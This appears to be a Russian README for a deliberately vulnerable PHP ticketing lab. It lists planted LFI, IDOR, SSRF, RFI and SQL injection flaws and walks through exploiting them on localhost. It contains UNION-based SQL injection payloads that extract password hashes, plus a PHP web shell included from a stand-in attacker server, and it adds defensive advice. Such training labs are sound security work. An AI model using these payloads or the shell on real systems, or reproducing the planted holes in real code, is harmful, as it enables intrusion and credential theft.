## Стек:
* PHP 8.0+
* MySQL


## 📂 Структура проекта
```
/public/
      - index.php
      - login.php
      - register.php
      - event.php
      - order.php
      - page.php               ← LFI-лоадер
      - pages/                 ← папка со всеми статическими страницами
             - about.php
             - faq.php
             - contacts.php
             - documents.php   ← RFI-уязвимость через параметр document
      - document_templates/    ← шаблоны документов
             - terms.php
             - privacy.php
             - refund.php
             - rules.php
      - admin/
             * dashboard.php
             * add_event.php
             * edit_event.php
             * check_image.php (для SSRF)
/src/
      - Db.php
      - Auth.php
      - Event.php
      - Order.php
/templates/
      - header.php
      - footer.php
      - event_list.php
      - event_detail.php
/config/
      - config.php
/uploads/

```
## 📊 Таблицы БД
```
users (id, email, password_hash, is_admin, created_at).
events (id, title, description, date, price, location, organizer_id).
orders (id, user_id, event_id, tickets_count, total_price, status).
```
## 🛠️ Реализованные уязвимости
- LFI (Local File Inclusion)
- IDOR (Insecure Direct Object Reference)
- SSRF (Server-Side Request Forgery)
- RFI (Remote File Inclusion)
  - Страница с документами `/page.php?page=documents&document=http://attacker-server/shell.php`
  - Отдельная страница `/include.php?file=http://attacker-server/shell.php`
  - Локальный тест (без внешнего сервера): `/page.php?page=documents&document=../test_inclusion.php`
- SQL - инъекция ради кайфа

### SQL инъекция

#### Уязвимость
SQL-инъекция реализована в поиске событий на главной странице. Поисковый запрос напрямую встраивается в SQL-запрос без надлежащей фильтрации или подготовки.

#### Эксплуатация

1. Проверка наличия уязвимости:
   - Откройте главную страницу http://localhost:8080/
   - Введите `' OR 1=1 -- -` в поле поиска и нажмите кнопку поиска
   - Результат: будут показаны все события (независимо от поискового запроса)

   Или используйте простой тест для отображения номеров столбцов:
   - Введите `' UNION SELECT 1, 2, 3, 4, 5, 6, 7, 8 -- -` в поле поиска
   - Это поможет понять, какие данные отображаются в каких столбцах

2. Получение информации о структуре базы данных:
   - Введите `' UNION SELECT 1, 2, 3, 4, 5, 6, 7, table_name FROM information_schema.tables WHERE table_schema = DATABASE() -- -` в поле поиска
   - Результат: список всех таблиц в базе данных (отображаются как события)
   - В поле email организатора будут отображены имена таблиц

3. Получение данных пользователей:
   - Введите `' UNION SELECT id, email, password_hash, NOW(), 0, 'hacked', id, email FROM users -- -` в поле поиска
   - Результат: в результатах поиска отобразятся строки с данными пользователей
   - Вы увидите email и хеши паролей администраторов

4. Получение данных о версии БД:
   - Введите `' UNION SELECT 1, 2, 3, NOW(), 5, 6, 7, version() FROM DUAL -- -` в поле поиска
   - Результат: версия MySQL будет отображаться в поле email организатора

5. Завершение запроса:
   - Символы `-- -` в конце запроса комментируют оставшуюся часть SQL-запроса, что важно для корректной работы инъекции

#### Защита от SQL-инъекций
В реальных проектах всегда используйте:
1. Подготовленные выражения (prepared statements)
2. Параметризованные запросы
3. Библиотеки ORM
4. Избегайте прямой конкатенации пользовательских данных в SQL-запросах

### RFI (Remote File Inclusion)

#### Уязвимость
В проекте реализованы две RFI уязвимости:
1. На странице документов в параметре `document`
2. На отдельной странице `include.php` в параметре `file`

Обе уязвимости позволяют включать произвольные PHP файлы с внешних серверов.

#### Эксплуатация

1. Настройте собственный веб-сервер с вредоносным PHP кодом, например:
   ```php
   <?php
   echo "<div style='color:red'>RFI успешно выполнен!</div>";
   system($_GET['cmd']); // Выполнение произвольных команд
   phpinfo(); // Вывод информации о PHP
   ?>
   ```

2. Сохраните этот код как `shell.php` и разместите его на публично доступном веб-сервере

3. Эксплуатируйте уязвимость:
   - Через страницу документов:
     ```
     http://localhost:8080/page.php?page=documents&document=http://ВАШ_СЕРВЕР/shell.php
     ```
   - Через отдельную страницу:
     ```
     http://localhost:8080/include.php?file=http://ВАШ_СЕРВЕР/shell.php
     ```

4. Для выполнения команд:
   ```
   http://localhost:8080/include.php?file=http://ВАШ_СЕРВЕР/shell.php&cmd=ls%20-la
   ```



#### Защита от RFI
В реальных проектах всегда:
1. Проверяйте и валидируйте все входные данные
2. Избегайте использования пользовательского ввода в функциях включения файлов
3. Используйте белый список разрешенных файлов/путей
4. Отключите в PHP `allow_url_include` и по возможности `allow_url_fopen`

## Как развернуть

### Docker Setup

1. Установите Docker и Docker Compose
2. Клонируйте репозиторий
3. Запустите контейнеры:
```
docker compose up -d
```
4. База данных инициализируется автоматически при запуске контейнера
5. Приложение доступно по адресу: http://localhost:8080
